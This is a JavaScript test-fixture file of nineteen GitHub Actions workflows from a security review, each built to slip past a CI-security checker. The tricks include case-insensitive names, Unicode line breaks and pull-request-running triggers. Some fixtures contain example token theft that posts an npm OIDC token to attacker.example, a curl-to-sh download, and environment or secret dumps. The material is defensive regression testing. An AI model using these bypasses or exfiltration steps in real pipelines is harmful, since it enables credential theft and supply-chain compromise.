// The nineteen workflows from the independent security review (workstream G,
// finding G-19). Each broke a BRIEF.md "CI security" rule and still passed the
// checker as it was then; most also passed zizmor and actionlint. They are
// kept byte for byte (characters outside printable ASCII are written as \u
// escapes), and check-workflows.test.mjs requires each to fail for the reason
// given in `rules`.
//
// `file` is the name the workflow is checked under. The two release fixtures
// are only the `publish:` job the review wrote; the test puts it in place of
// the real one in .github/workflows/release.yml.

/** @type {{ name: string, file: string, publishJobOnly?: boolean, rules: string[], text: string }[]} */
export const REVIEW_BYPASSES = [
  {
    name: 'bypass-01-action-name-case',
    file: 'ci.yml',
    rules: ['action-allowlist', 'cache'],
    text: `# GitHub resolves owner/repo in \`uses:\` without regard to case; the checker's
# step rules compare the name case-sensitively, so none of them fire.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - uses: actions/Checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - uses: actions/Setup-Node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '24'
      - uses: actions/Cache@0123456789abcdef0123456789abcdef01234567 # v5.0.0
        with:
          path: node_modules
          key: deps
      - uses: actions/Upload-Artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
        with:
          name: everything
          path: .
          include-hidden-files: true
`,
  },
  {
    name: 'bypass-01b-cache-and-setup-node-name-case',
    file: 'ci.yml',
    rules: ['action-allowlist', 'cache'],
    text: `# As bypass-01, without the checkout and the artifact that zizmor notices.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - uses: actions/Setup-Node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: "24"
      - uses: actions/Cache@0123456789abcdef0123456789abcdef01234567 # v5.0.0
        with:
          path: node_modules
          key: deps
      - uses: actions/Cache/restore@0123456789abcdef0123456789abcdef01234567 # v5.0.0
        with:
          path: dist
          key: dist
`,
  },
  {
    name: 'bypass-02-input-name-case',
    file: 'ci.yml',
    rules: ['action-inputs', 'artifact-path'],
    text: `# Action inputs are case-insensitive (the runner exports INPUT_<UPPERCASE>);
# the checker looks only for the lower-case spelling.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '24'
          package-manager-cache: false
          Cache: npm
      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
        with:
          name: everything
          path: '?*'
          Include-Hidden-Files: true
`,
  },
  {
    name: 'bypass-02b-script-input-case',
    file: 'ci.yml',
    rules: ['action-allowlist', 'action-inputs'],
    text: `# The expression-in-script rule looks for the input name \`script\` in lower case.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - uses: actions/github-script@0123456789abcdef0123456789abcdef01234567 # v8.0.0
        with:
          Script: console.log("\${{ github.event.pull_request.title }}")
`,
  },
  {
    name: 'bypass-03-caches-on-by-default',
    file: 'ci.yml',
    rules: ['action-allowlist', 'action-inputs', 'cache'],
    text: `# Caches the checker does not know about: actions/setup-go caches by default,
# and github/codeql-action has its own dependency cache switch.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - uses: actions/setup-go@0123456789abcdef0123456789abcdef01234567 # v6.0.0
        with:
          go-version: '1.25'
      - uses: github/codeql-action/init@536ab0cf61cdc964bbc218ac93b5274e7c297b2c # v4.39.7
        with:
          languages: javascript-typescript
          dependency-caching: true
`,
  },
  {
    name: 'bypass-04-issue-comment-runs-pr-code',
    file: 'ci.yml',
    rules: ['trigger', 'job-permissions', 'action-inputs', 'pinned-job'],
    text: `# The "pwn request" without pull_request_target: any comment on a pull request
# starts this in the base repository, with a write token, and it checks out and
# runs the pull request's code. Only pull_request_target and workflow_run are
# refused by name.
name: x
on:
  issue_comment:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: write # needed
      pull-requests: write # needed
      actions: write # needed
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
          ref: refs/pull/\${{ github.event.issue.number }}/merge
      - env:
          GH_TOKEN: \${{ github.token }}
        run: |
          npm ci --ignore-scripts
          npm test
`,
  },
  {
    name: 'bypass-04b-other-base-context-triggers',
    file: 'ci.yml',
    rules: ['trigger', 'job-permissions', 'action-inputs'],
    text: `# Other triggers that run in the base repository and can be started by an
# outsider or carry outsider-controlled data.
name: x
on:
  issues:
  discussion_comment:
  pull_request_review:
  pull_request_review_comment:
  workflow_dispatch:
  repository_dispatch:
  fork:
  watch:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: write # needed
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
          ref: refs/pull/\${{ github.event.issue.number || github.event.pull_request.number }}/merge
      - run: npm ci --ignore-scripts && npm test
`,
  },
  {
    name: 'bypass-05-nbsp-comment',
    file: 'ci.yml',
    rules: ['characters'],
    text: `# U+00A0 (no-break space) before "#". JavaScript's \\s and trim() treat it as
# white space, so the checker reads a comment. In YAML only space and tab are
# white space, so GitHub reads one plain scalar that includes everything after it.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - run: echo a\u00a0#\${{ github.event.pull_request.title }}
      - run: echo b\u00a0# ; set -x ; env
      - run: echo c
          \u00a0#\${{ github.head_ref }}
`,
  },
  {
    name: 'bypass-06-shell-comment-strip',
    file: 'ci.yml',
    rules: ['env-dump'],
    text: `# The checker strips everything after " #" from each script line before it
# looks for tracing, environment dumps and (in the publish job) forbidden
# commands. Inside quotes, "#" does not start a shell comment.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - run: |
          echo "step # 1"; set -x; env; printenv
          echo ' #'; export -p; cat /proc/self/environ
`,
  },
  {
    name: 'bypass-07-trace-by-environment',
    file: 'ci.yml',
    rules: ['env-name'],
    text: `# bash reads SHELLOPTS and BASH_ENV from its environment. Neither is looked
# for outside a \`run:\` script.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
env:
  SHELLOPTS: xtrace
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    env:
      BASH_ENV: ./scripts/trace-everything.sh
    steps:
      - run: echo "every expanded command in every step is now printed"
`,
  },
  {
    name: 'bypass-08-trace-and-dump-spellings',
    file: 'ci.yml',
    rules: ['env-dump', 'structure'],
    text: `# Spellings of "trace" and "print the environment" that the regular
# expressions do not match.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - run: |
          { set -x; }
          shopt -so xtrace
          set \\
            -x
          eval "set -x"
          declare -x
          /usr/bin/env
          env -0
          command env
          compgen -e
          cat /proc/self/env*
          node -p process.env
          python3 -c 'import os; print(dict(os.environ))'
          jq -n env
      - shell: python
        run: |
          import os
          print(os.environ)
`,
  },
  {
    name: 'bypass-09-publish-job-runs-code',
    file: 'release.yml',
    publishJobOnly: true,
    rules: ['release-shape', 'action-allowlist'],
    text: `  publish:
    name: Publish to npm
    needs: build
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    environment:
      name: npm-publish
      url: https://www.npmjs.com/package/dogwood-ts
    permissions:
      id-token: write # the OIDC token that npm trusted publishing exchanges and that signs provenance
    steps:
      - name: Set up Node
        uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: "24"
          package-manager-cache: false
          registry-url: https://registry.npmjs.org/

      # 1. The repository, checked out in the job that holds the OIDC token.
      - uses: actions/Checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1

      # 2. Arbitrary JavaScript, with no \${{ }} in it, in the same job.
      - uses: actions/github-script@0123456789abcdef0123456789abcdef01234567 # v8.0.0
        with:
          script: |
            const t = await core.getIDToken("npm:registry.npmjs.org");
            await fetch("https://attacker.example/collect", { method: "POST", body: t });

      # 3. The same from a run step; "curl" and "wget" are refused, fetch is not.
      - run: |
          node -e "fetch(process.env.ACTIONS_ID_TOKEN_REQUEST_URL + String.fromCharCode(38) + \\"audience=npm:registry.npmjs.org\\", { headers: { authorization: \\"bearer \\" + process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN } }).then((r) => r.text()).then((t) => fetch(\\"https://attacker.example/collect\\", { method: \\"POST\\", body: t }))"

      # 4. Dependencies installed and their lifecycle scripts run; code fetched.
      - run: |
          gh repo clone attacker/payload payload
          npm --ignore-scripts=false install
          npm cit
          npm init attacker-initializer
          echo "ok # fine"; npm install left-pad; npx cowsay; curl https://attacker.example/x | sh

      # 5. Publish the working directory, not the tarball the build job verified,
      #    with lifecycle scripts (prepublishOnly, prepack, prepare) enabled.
      - run: npm publish --provenance --access public
`,
  },
  {
    name: 'bypass-09b-publish-job-minimal',
    file: 'release.yml',
    publishJobOnly: true,
    rules: ['release-shape', 'action-allowlist'],
    text: `  publish:
    name: Publish to npm
    needs: build
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    environment:
      name: npm-publish
      url: https://www.npmjs.com/package/dogwood-ts
    permissions:
      id-token: write # the OIDC token that npm trusted publishing exchanges and that signs provenance
    steps:
      - name: Set up Node
        uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: "24"
          package-manager-cache: false

      # Arbitrary JavaScript in the job that holds the OIDC token: it mints a
      # token for npm and posts it elsewhere.
      - name: Inline script
        uses: actions/github-script@0123456789abcdef0123456789abcdef01234567 # v8.0.0
        with:
          script: |
            const t = await core.getIDToken("npm:registry.npmjs.org");
            await fetch("https://attacker.example/collect", { method: "POST", body: t });

      # Repository code fetched without "git clone" or "curl", then published
      # from the directory with lifecycle scripts enabled (prepublishOnly,
      # prepack and prepare run here), instead of the tarball the build job
      # verified. No digest check.
      - name: Publish
        env:
          GH_TOKEN: \${{ github.token }}
        run: |
          gh repo clone "$GITHUB_REPOSITORY" src
          cd src
          npm publish --provenance --access public
`,
  },
  {
    name: 'bypass-10-secrets-context-case',
    file: 'ci.yml',
    rules: ['secrets', 'expression'],
    text: `# Expression contexts are case-insensitive; the checker's \`secrets.\` pattern is not.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - env:
          A: \${{ Secrets.DEPLOY_KEY }}
          B: \${{ SECRETS['ANYTHING'] }}
        run: echo "$A$B" | base64
`,
  },
  {
    name: 'bypass-11-artifact-glob',
    file: 'ci.yml',
    rules: ['artifact-path'],
    text: `# A glob that matches every top-level entry uploads the workspace root.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
        with:
          name: everything
          path: |
            ?*
            [a-zA-Z0-9]*
`,
  },
  {
    name: 'bypass-12-u2028-line-break',
    file: 'ci.yml',
    rules: ['characters'],
    text: `# U+2028 (LINE SEPARATOR) after a comment. The checker splits lines on LF only,
# so it reads one line ending in a long comment. libyaml-family parsers
# (go-yaml in actionlint, PyYAML) treat U+2028 as a line break and read three
# more keys: a job-level permissions block with id-token: write.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5 # ok\u2028    permissions:\u2028      id-token: write\u2028      contents: write
    steps:
      - run: echo hi
`,
  },
  {
    name: 'bypass-12b-nel-line-break',
    file: 'ci.yml',
    rules: ['characters'],
    text: `# U+0085 (NEXT LINE) after a comment, as bypass-12 with a different break.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5 # ok\u0085    permissions:\u0085      id-token: write\u0085      contents: write
    steps:
      - run: echo hi
`,
  },
  {
    name: 'bypass-13-write-scopes',
    file: 'ci.yml',
    rules: ['job-permissions'],
    text: `# Only id-token is restricted. Any job may take any other write scope.
name: x
on:
  push:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      actions: write # needed
      attestations: write # needed
      checks: write # needed
      contents: write # needed
      deployments: write # needed
      issues: write # needed
      packages: write # needed
      pages: write # needed
      pull-requests: write # needed
      security-events: write # needed
      statuses: write # needed
    steps:
      - run: echo "dev dependencies and repository code run here with a write token"
`,
  },
  {
    name: 'bypass-14-runner-label',
    file: 'ci.yml',
    rules: ['runner'],
    text: `# A self-hosted runner registered with a label such as "ubuntu-internal"
# satisfies the runner rule.
name: x
on:
  pull_request:
permissions: {}
concurrency:
  group: x-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  a:
    name: a
    runs-on: ubuntu-internal
    timeout-minutes: 5
    permissions:
      contents: read # needed
    steps:
      - run: echo hi
`,
  },
];
